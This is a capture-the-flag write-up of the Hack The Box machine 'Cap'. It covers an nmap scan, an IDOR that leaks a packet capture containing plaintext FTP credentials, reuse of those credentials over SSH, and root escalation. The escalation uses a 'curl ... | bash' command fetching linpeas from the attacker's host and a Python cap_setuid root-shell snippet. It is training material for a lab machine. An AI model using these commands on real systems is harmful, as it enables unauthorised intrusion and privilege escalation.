---
layout: guide
title: "Cap Writeup - HTB"
topics:
  - nmap
  - ftp
  - wireshark
  - ssh
  - linpeas
  - privilege escalation
  - vulnerability exploitation
  - enumeration
last_updated: 2025-09-10
terminal_title: xoelrdgz@github:~/guides/cap-writeup
terminal_path: ~/guides/cap-writeup
terminal_command: cat guide.md
---

Machine Info by HTB: Cap is an easy difficulty Linux machine running an HTTP server that performs administrative functions including performing network captures. Improper controls result in Insecure Direct Object Reference (IDOR) giving access to another user's capture. The capture contains plaintext credentials and can be used to gain foothold. A Linux capability is then leveraged to escalate to root.

## Enumeration

We start the enumeration phase by performing a very extensive `nmap` scan.

```bash
nmap -sCV -A -p- -T4 10.10.10.245
```

![Nmap Scan](/assets/cap/scan.png)

We can see here that we have 3 open ports with 3 key services running on them. We will see if we can take something interesting from any of them.

### FTP

![FTP](/assets/cap/ftp.png)

As login fails we can conclude that anonymous login is disabled.

### HTTP

If we access `10.10.10.245` we can see a dashboard, on `/ip` and `/netstat` we can see the output of these commands. So we have here an interesting point.

![Dashboard](/assets/cap/dashboard.png)

![Netstat](/assets/cap/netstat.png)

On `http://10.10.10.245/data/2` we have a very clear Insecure Direct Object Reference (IDOR), if we try to access `/0` we can get real data from another user and download it.

![Data 0](/assets/cap/data_0.png)

This gives us the file `0.pcap`. So a packet capture file that we can analyze with Wireshark.

## Foothold

![Wireshark](/assets/cap/wireshark.png)

We found some unencrypted traffic with the `FTP` credentials `nathan Buck3tH4TF0RM3!`. If we access the `FTP` server with these credentials we can access the following flag:

![FTP File](/assets/cap/ftp_file.png)

We can try to use the same credentials with `SSH` as this is a common mispractice:

![SSH](/assets/cap/ssh.png)

Bingo, we are inside the host.

## Privilege Escalation

Now that we are inside we'll use the `linpeas.sh` script to see possible Privilege Escalation vectors. We have to open an HTTP server with `sudo python3 -m http.server 80` (Has to be on the same location that our script). And then we execute `curl http://10.10.14.50/linpeas.sh | bash` on the target machine (IP is our HTB VPN IP).

![Linpeas](/assets/cap/linpeas.png)

If we focus on orange and red alerts (95% vectors) we found that this machine is vulnerable to CVE-2021-3560 and /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip.

After reviewing both vulnerabilities we can conclude that the Python one is way easier to exploit that CVE-2021-3560. If we see the documentation we can see that `cap_setuid` allows the process to gain setuid priveleges without being root. So this allows us to switch uid to 0 (root uid).

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

Executing this commands on python3.8 will have this effect:

![Root](/assets/cap/root.png)

We have gained root access and found both flags.
